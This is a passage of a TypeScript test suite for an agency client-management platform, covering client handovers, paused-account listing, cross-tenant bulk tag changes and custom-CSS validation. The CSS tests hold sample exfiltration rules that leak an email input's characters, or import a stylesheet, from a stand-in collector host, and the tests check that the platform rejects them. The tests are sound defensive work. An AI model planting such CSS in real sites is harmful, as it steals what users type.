    const client = await newClient(h, harborDigital.id);
    const basic = await plan(h, harborDigital.id, ['contacts']);
    ok(await harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id }), 'putting it on a plan');
    const made = await offer(client.id);
    ok(await kestrel().call('handovers.accept', { id: made.id }), 'Kestrel accepting');
    const listed = ok<{ clients: ClientOut[] }>(await kestrel().call('clients.list', {}), "Kestrel's clients").clients.find((c) => c.id === client.id);
    expect(listed?.clientPlanId, "Kestrel's client list names Harbor's Client plan").toBeNull();
    expect(code(await kestrel().call('client-plans.seats.get', { subAccountId: client.id })), 'Kestrel reading its new client').toBe('ok');
  });
});

describe('Client lists and bulk changes', () => {
  it('regression: the client list asked for Sub-accounts that are not paused, over REST and the CLI, lists the paused ones', async () => {
    const client = await newClient(h);
    ok(await harbor().call('clients.pause', { id: client.id }), 'pausing');
    for (const d of h.as(OWNER).drivers) {
      const listed = ok<{ clients: ClientOut[] }>(await d.call('clients.list', { paused: false, limit: 200 }), 'listing');
      expect(
        listed.clients.filter((c) => c.pausedAt !== null).map((c) => c.name),
        `paused Sub-accounts listed as not paused over ${d.surface}`,
      ).toEqual([]);
    }
  });

  it('a bulk change naming one id out of reach among hundreds changes nothing and names it; repeated ids change each Sub-account once', async () => {
    const cedar = h.world.subAccount('Cedar').id;
    const acme = h.world.subAccount('Acme').id;
    const birch = h.world.subAccount('Birch').id;
    const tag = fresh('wide');
    const ids = [...Array.from({ length: 300 }, () => cedar), acme];
    const lee = await rest(h, 'Lee').call('clients.bulk.start', { subAccountIds: ids, change: { addTags: [tag] } });
    expect(code(lee)).toBe('not_found');
    expect(lee.ok ? '' : lee.error.message).toContain(acme);
    expect(ok<{ count: number }>(await harbor().call('clients.list', { tag }), 'listing').count).toBe(0);
    const started = await harbor().call('clients.bulk.start', { subAccountIds: ids, change: { addTags: [tag] } });
    const job = ok<{ id: string }>(started, 'the Owner');
    const ran = ok<{ items: { subAccountId: string; status: string }[] }>(await harbor().call('clients.bulk.get', { id: job.id }), 'reading the job');
    expect(ran.items.map((i) => [i.subAccountId, i.status])).toEqual([
      [cedar, 'done'],
      [acme, 'done'],
    ]);
    const { rows } = await h.pools.admin.query<{ record_id: string }>('SELECT record_id FROM activity_log_lines WHERE entry_id = $1 ORDER BY record_id', [entryOf(started, 'the bulk change')]);
    expect(rows.map((r) => r.record_id), 'one line per Sub-account in the one entry').toEqual([cedar, acme].sort());
    expect(code(await kestrel().call('clients.bulk.get', { id: job.id })), "Kestrel reading Harbor's bulk job").toBe('not_found');
    const leeOnBay = h.as('Lee', { brand: 'Bay' }).driver('rest');
    const bayTag = fresh('bay');
    const crossing = await leeOnBay.call('clients.bulk.start', { subAccountIds: [...Array.from({ length: 300 }, () => birch), cedar], change: { addTags: [bayTag] } });
    expect(code(crossing)).toBe('not_found');
    expect(crossing.ok ? '' : crossing.error.message).toContain(cedar);
    expect(ok<{ count: number }>(await rest(h, OWNER).call('clients.list', { tag: bayTag }), 'listing').count).toBe(0);
    const bayJob = ok<{ id: string }>(
      await leeOnBay.call('clients.bulk.start', { subAccountIds: Array.from({ length: 300 }, () => birch), change: { addTags: [bayTag] } }),
      "Lee on Bay's host",
    );
    const bayRan = ok<{ items: { subAccountId: string; status: string }[] }>(await leeOnBay.call('clients.bulk.get', { id: bayJob.id }), "reading Lee's job");
    expect(bayRan.items.map((i) => [i.subAccountId, i.status])).toEqual([[birch, 'done']]);
  });
});

describe('Agency CSS loads nothing from outside the page', () => {
  it('regression: CSS that fetches an outside address, such as one per character an input holds, is saved', async () => {
    for (const css of [
      'input[data-field="email"][value^="a"] { background-image: url(https://collector.example/a); }',
      'input[data-field="email"][value^="b"] { background-image: url("//collector.example/b"); }',
      '@import url("https://collector.example/x.css");\n.a { color: red; }',
      '.logo { background-image: url(/assets/logo.png); }',
    ]) {
      const out = await harbor().call('brands.css.set', { brandId: bay.id, css });
      expect(code(out), `saving ${JSON.stringify(css)}: ${said(out)}`).toBe('invalid_input');
    }
  });

  it('holds: CSS whose only addresses are data: ones is saved', async () => {
    for (const css of ['.dot { background-image: url("data:image/png;base64,iVBORw0KGgo="); }']) {
      const out = await harbor().call('brands.css.set', { brandId: bay.id, css });
      expect(code(out), `saving ${JSON.stringify(css)}: ${said(out)}`).toBe('ok');
    }
  });
});
